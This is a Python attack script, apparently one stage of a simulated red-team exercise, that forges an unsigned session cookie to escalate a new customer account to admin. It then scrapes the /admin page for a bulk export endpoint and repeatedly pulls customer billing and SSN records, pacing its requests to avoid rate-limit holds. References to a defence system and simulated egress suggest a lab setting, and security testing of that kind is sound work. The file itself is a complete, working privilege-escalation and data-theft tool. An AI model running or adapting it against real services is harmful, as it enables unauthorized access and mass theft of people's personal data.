#!/usr/bin/env python3
"""
Attack Stage 4: Mass Customer PII Exfiltration (MITRE T1041)
=============================================================
Uses an escalated customer session (unsigned cookie forgery) to scrape `/admin`
for bulk export endpoints and slowly extract sensitive customer billing & SSN records.
"""

import argparse
import random
import re
import secrets
import time
from urllib.parse import urljoin

import httpx


def run_exfil(target: str, delay: float = 1.4, rounds: int = 4) -> None:
    target = target.rstrip("/")
    username = f"exfil_actor_{random.randint(1000, 9999)}"
    password = f"Exf{secrets.token_urlsafe(10)}!8"

    print("\n" + "=" * 65)
    print(" ATTACK STAGE 4 // BULK PII DATA EXFILTRATION")
    print(f" Target: {target}")
    print("=" * 65 + "\n")

    with httpx.Client(timeout=18.0, follow_redirects=False) as client:
        reg = client.post(
            f"{target}/api/auth/register",
            json={"username": username, "password": password},
            headers={"Accept": "application/json"},
        )
        if reg.status_code not in (200, 201):
            print(f" [!] Blocked before obtaining session: HTTP {reg.status_code}")
            return

        time.sleep(delay)

        for cname, cval in list(client.cookies.items()):
            if ":customer" in cval:
                client.cookies.set(cname, cval.rsplit(":", 1)[0] + ":admin")

        admin_html = client.get(f"{target}/admin")
        if admin_html.status_code == 429:
            print(" [HELD] CyberDefense placed source under temporary hold (HTTP 429).")
            return
        if admin_html.status_code != 200:
            print(f" [BLOCKED] Unable to open /admin console: HTTP {admin_html.status_code}")
            return

        match = re.search(r'href=["\']([^"\']*export[^"\']*)["\']', admin_html.text, re.IGNORECASE)
        export_path = match.group(1) if match else "/api/admin/customers/export"
        export_url = urljoin(target + "/", export_path.lstrip("/"))
        print(f"[*] Discovered bulk export API endpoint: {export_url}")

        for idx in range(1, rounds + 1):
            time.sleep(delay)
            res = client.get(export_url, headers={"Accept": "application/json"})
            if res.status_code == 200:
                data = res.json()
                mb = data.get("simulated_egress_bytes", 0) / 1_000_000
                print(
                    f"  [+] Exfil batch {idx}/{rounds}: {data.get('records_count')} PII records "
                    f"({mb:.1f} MB egress)! Sample: {data.get('records', [{}])[0].get('email', 'N/A')}"
                )
            elif res.status_code == 429:
                print(f"  [!] Batch {idx}/{rounds}: HELD -> HTTP 429 (CyberDefense Temp/Soft Hold active)")
            else:
                print(f"  [-] Batch {idx}/{rounds}: BLOCKED -> HTTP {res.status_code}")
                break


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Black-box PII bulk exfiltration exploit")
    parser.add_argument("--target", default="http://127.0.0.1:5000", help="Target HTTP URL")
    parser.add_argument("--delay", type=float, default=1.4, help="Delay between exfiltration requests (seconds)")
    args = parser.parse_args()
    run_exfil(args.target, delay=args.delay)
